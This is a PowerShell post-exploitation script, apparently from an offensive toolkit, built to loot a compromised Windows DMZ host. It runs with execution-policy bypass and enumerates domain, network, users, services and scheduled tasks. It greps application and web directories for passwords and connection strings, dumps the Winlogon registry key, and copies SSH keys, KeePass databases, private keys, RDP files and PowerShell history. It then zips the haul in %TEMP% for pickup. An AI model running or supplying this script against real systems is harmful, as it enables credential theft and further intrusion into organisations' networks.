<#
dmz_loot_windows.ps1 - Windows DMZ foothold loot script

Usage (from an elevated PowerShell prompt if possible):

  powershell -ep bypass -File .\dmz_loot_windows.ps1

It will:
  - Collect system, domain, and network context
  - Dump users, groups, sessions, services, tasks
  - Sweep common app/web dirs for config creds
  - Collect SSH keys, RDP files, “interesting” extensions
  - Pack everything into a ZIP in %TEMP%
#>

Set-StrictMode -Version Latest
$ErrorActionPreference = "SilentlyContinue"

# ------------------ Setup ------------------

$ts   = Get-Date -Format "yyyy-MM-dd_HH-mm-ss"
$hostName = $env:COMPUTERNAME
$baseDir  = Join-Path $env:TEMP "dmz_loot_${hostName}_$ts"
New-Item -ItemType Directory -Path $baseDir | Out-Null

function Log {
    param([string]$msg)
    $line = "[{0}] {1}" -f (Get-Date -Format "HH:mm:ss"), $msg
    Write-Host $line
    Add-Content -Path (Join-Path $baseDir "loot.log") -Value $line
}

Log "=== DMZ Windows loot script starting on $hostName at $ts ==="
Log "Loot directory: $baseDir"

# Helper: safe run
function Run-Command {
    param(
        [string]$FilePath,
        [string]$Arguments,
        [string]$OutFile
    )
    try {
        & $FilePath $Arguments 2>&1 | Out-File -FilePath $OutFile -Encoding UTF8
    } catch {
        "Error running $FilePath $Arguments`n$_" | Out-File -FilePath $OutFile -Encoding UTF8
    }
}

# ------------------ 1. System / Domain / Network context ------------------

Log "[*] Collecting system, domain, and network info"

$sysFile = Join-Path $baseDir "system_network.txt"

@"
===== systeminfo =====
"@ | Out-File -FilePath $sysFile -Encoding UTF8
systeminfo 2>&1 | Out-File -Append -FilePath $sysFile

@"
`n===== hostname / whoami / whoami /all =====
"@ | Out-File -Append -FilePath $sysFile
hostname 2>&1 | Out-File -Append -FilePath $sysFile
whoami 2>&1 | Out-File -Append -FilePath $sysFile
whoami /all 2>&1 | Out-File -Append -FilePath $sysFile

@"
`n===== ipconfig /all =====
"@ | Out-File -Append -FilePath $sysFile
ipconfig /all 2>&1 | Out-File -Append -FilePath $sysFile

@"
`n===== route print =====
"@ | Out-File -Append -FilePath $sysFile
route print 2>&1 | Out-File -Append -FilePath $sysFile

@"
`n===== arp -a =====
"@ | Out-File -Append -FilePath $sysFile
arp -a 2>&1 | Out-File -Append -FilePath $sysFile

@"
`n===== netstat -ano =====
"@ | Out-File -Append -FilePath $sysFile
netstat -ano 2>&1 | Out-File -Append -FilePath $sysFile

@"
`n===== Domain / AD context (where applicable) =====
"@ | Out-File -Append -FilePath $sysFile

try {
    $cs = Get-WmiObject Win32_ComputerSystem
    "Domain      : {0}" -f $cs.Domain        | Out-File -Append -FilePath $sysFile
    "DomainRole  : {0}" -f $cs.DomainRole    | Out-File -Append -FilePath $sysFile
    "PartOfDomain: {0}" -f $cs.PartOfDomain  | Out-File -Append -FilePath $sysFile
} catch {}

"==== nltest (if available) ====" | Out-File -Append -FilePath $sysFile
nltest /dsgetdc: 2>&1         | Out-File -Append -FilePath $sysFile
nltest /dclist: 2>&1          | Out-File -Append -FilePath $sysFile

"==== gpresult /r (if available) ====" | Out-File -Append -FilePath $sysFile
gpresult /r 2>&1 | Out-File -Append -FilePath $sysFile

# ------------------ 2. Users / Groups / Sessions ------------------

Log "[*] Collecting users, groups, sessions"

$ugFile = Join-Path $baseDir "users_groups_sessions.txt"

@"
===== Local users =====
"@ | Out-File -FilePath $ugFile -Encoding UTF8
net user 2>&1 | Out-File -Append -FilePath $ugFile

@"
`n===== Local groups =====
"@ | Out-File -Append -FilePath $ugFile
net localgroup 2>&1 | Out-File -Append -FilePath $ugFile

@"
`n===== Users in key groups (Administrators, Remote Desktop Users, etc.) =====
"@ | Out-File -Append -FilePath $ugFile
foreach ($grp in "Administrators","Remote Desktop Users","Remote Management Users","Users","Backup Operators","Power Users") {
    "---- $grp ----" | Out-File -Append -FilePath $ugFile
    net localgroup "$grp" 2>&1 | Out-File -Append -FilePath $ugFile
}

@"
`n===== Logged-on sessions (query user / qwinsta) =====
"@ | Out-File -Append -FilePath $ugFile
query user 2>&1   | Out-File -Append -FilePath $ugFile
qwinsta 2>&1      | Out-File -Append -FilePath $ugFile

# ------------------ 3. Processes / Services / Scheduled Tasks ------------------

Log "[*] Collecting processes, services, and scheduled tasks"

$procFile  = Join-Path $baseDir "processes.txt"
$svcFile   = Join-Path $baseDir "services.txt"
$tasksFile = Join-Path $baseDir "scheduled_tasks.txt"

"===== tasklist /v =====" | Out-File -FilePath $procFile -Encoding UTF8
tasklist /v 2>&1 | Out-File -Append -FilePath $procFile

"===== Get-Process =====" | Out-File -Append -FilePath $procFile
Get-Process 2>&1 | Out-File -Append -FilePath $procFile

"===== Services (sc query) =====" | Out-File -FilePath $svcFile -Encoding UTF8
sc query type= service state= all 2>&1 | Out-File -Append -FilePath $svcFile

"===== Get-Service =====" | Out-File -Append -FilePath $svcFile
Get-Service 2>&1 | Out-File -Append -FilePath $svcFile

"===== Scheduled tasks (schtasks) =====" | Out-File -FilePath $tasksFile -Encoding UTF8
schtasks /query /fo LIST /v 2>&1 | Out-File -Append -FilePath $tasksFile

# ------------------ 4. Installed software / interesting registry keys ------------------

Log "[*] Dumping installed software and a few registry spots"

$regDir = Join-Path $baseDir "registry"
New-Item -ItemType Directory -Path $regDir | Out-Null

# Installed software (classic uninstall keys)
$softwareFile = Join-Path $regDir "installed_software.txt"

@"
===== HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall =====
"@ | Out-File -FilePath $softwareFile -Encoding UTF8
Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall' 2>&1 |
    ForEach-Object {
        $d = Get-ItemProperty $_.PsPath 2>$null
        if ($d.DisplayName) {
            "{0} - {1}" -f $d.DisplayName, $d.DisplayVersion
        }
    } | Out-File -Append -FilePath $softwareFile

@"
`n===== HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall =====
"@ | Out-File -Append -FilePath $softwareFile
Get-ChildItem 'HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall' 2>&1 |
    ForEach-Object {
        $d = Get-ItemProperty $_.PsPath 2>$null
        if ($d.DisplayName) {
            "{0} - {1}" -f $d.DisplayName, $d.DisplayVersion
        }
    } | Out-File -Append -FilePath $softwareFile

# A couple of “interesting” keys (just exported for offline review)
Run-Command reg.exe "query HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon /s" (Join-Path $regDir "winlogon.txt")
Run-Command reg.exe "query HKLM\SYSTEM\CurrentControlSet\Services /s"           (Join-Path $regDir "services_tree.txt")

# ------------------ 5. File system loot: config / creds / keys ------------------

Log "[*] Sweeping file system for configs, keys, and possible creds"

$fsDir = Join-Path $baseDir "filesystem"
New-Item -ItemType Directory -Path $fsDir | Out-Null

# Target roots for scanning
$targets = @(
    "C:\inetpub",
    "C:\xampp",
    "C:\Program Files",
    "C:\Program Files (x86)",
    "C:\ProgramData",
    "C:\Users"
)

# Extensions to search (configs etc.)
$exts = @("*.config","*.conf","*.ini","*.xml","*.yml","*.yaml","*.json","*.php","*.env","*.properties","*.txt")

# Keywords to grep for “creds-ish” content
$patterns = @(
    "password","passwd","pwd","user=","username=","auth=",
    "connection string","conn_str","db_user","db_pass","Data Source=","Server=","Initial Catalog="
)

foreach ($t in $targets) {
    if (Test-Path $t) {
        Log "[-] Scanning $t"
        $safeName = $t.TrimEnd('\').Replace(":\","_").Replace("\","_")
        $listFile = Join-Path $fsDir "${safeName}_files.txt"
        $grepFile = Join-Path $fsDir "${safeName}_grep_creds.txt"

        # File listing (depth-limited to keep it manageable)
        try {
            Get-ChildItem -Path $t -Recurse -ErrorAction SilentlyContinue -File -Force |
                Select-Object FullName, Length, LastWriteTime |
                Out-File -FilePath $listFile -Encoding UTF8
        } catch {}

        # Grep for patterns in config-ish files
        foreach ($pattern in $patterns) {
            try {
                Get-ChildItem -Path $t -Recurse -ErrorAction SilentlyContinue -Include $exts -File -Force |
                    ForEach-Object {
                        Select-String -Path $_.FullName -Pattern $pattern -SimpleMatch -ErrorAction SilentlyContinue
                    } |
                    ForEach-Object {
                        "{0}:{1}: {2}" -f $_.Path, $_.LineNumber, $_.Line
                    } | Out-File -Append -FilePath $grepFile -Encoding UTF8
            } catch {}
        }
    }
}

# ------------------ 6. SSH keys, RDP files, “interesting” stuff in user profiles ------------------

Log "[*] Looting user profiles (SSH keys, RDP, interesting extensions, history-like files)"

$userLootDir = Join-Path $baseDir "user_profiles"
New-Item -ItemType Directory -Path $userLootDir | Out-Null

$interestingExts = @("*.kdbx","*.ppk","*.pem","*.key","*.rdp","*.sql","*.bak")

Get-ChildItem "C:\Users" -Directory -ErrorAction SilentlyContinue | ForEach-Object {
    $uDir = $_.FullName
    $uName = $_.Name
    $thisUserDir = Join-Path $userLootDir $uName
    New-Item -ItemType Directory -Path $thisUserDir | Out-Null

    # SSH keys
    $sshPath = Join-Path $uDir ".ssh"
    if (Test-Path $sshPath) {
        Log "  -> Copying SSH keys for $uName"
        Copy-Item $sshPath -Destination (Join-Path $thisUserDir "ssh") -Recurse -Force -ErrorAction SilentlyContinue
    }

    # RDP files
    Get-ChildItem $uDir -Recurse -ErrorAction SilentlyContinue -Include "*.rdp" |
        Copy-Item -Destination (Join-Path $thisUserDir "rdp") -Force -ErrorAction SilentlyContinue

    # “Interesting” extensions
    Get-ChildItem $uDir -Recurse -ErrorAction SilentlyContinue -Include $interestingExts |
        Copy-Item -Destination (Join-Path $thisUserDir "interesting") -Force -ErrorAction SilentlyContinue

    # Basic browser / RDP hints
    $defaultRdp = Join-Path $uDir "Documents\Default.rdp"
    if (Test-Path $defaultRdp) {
        Copy-Item $defaultRdp -Destination (Join-Path $thisUserDir "Default.rdp") -Force -ErrorAction SilentlyContinue
    }

    # History-like files (PowerShell, cmd)
    $pwshHistory = Join-Path $uDir "AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
    if (Test-Path $pwshHistory) {
        Copy-Item $pwshHistory -Destination (Join-Path $thisUserDir "ConsoleHost_history.txt") -Force -ErrorAction SilentlyContinue
    }

    $cmdHistory = Join-Path $uDir "AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\*.txt"
    Get-ChildItem $cmdHistory -ErrorAction SilentlyContinue |
        Copy-Item -Destination (Join-Path $thisUserDir "PSHistory") -Force -ErrorAction SilentlyContinue
}

# ------------------ 7. Credential manager / saved targets metadata (no decryption) ------------------

Log "[*] Listing Credential Manager targets (metadata only)"

$credFile = Join-Path $baseDir "credential_manager.txt"
"===== cmdkey /list =====" | Out-File -FilePath $credFile -Encoding UTF8
cmdkey /list 2>&1 | Out-File -Append -FilePath $credFile

# ------------------ 8. Pack results ------------------

Log "[*] Packing loot into ZIP"

$zipPath = Join-Path $env:TEMP ("dmz_loot_{0}_{1}.zip" -f $hostName, $ts)
try {
    Compress-Archive -Path $baseDir -DestinationPath $zipPath -Force
    Log "[+] Done. Loot archive: $zipPath"
    Write-Output $zipPath
} catch {
    Log "[!] Failed to create ZIP: $_"
    Write-Output $baseDir
}
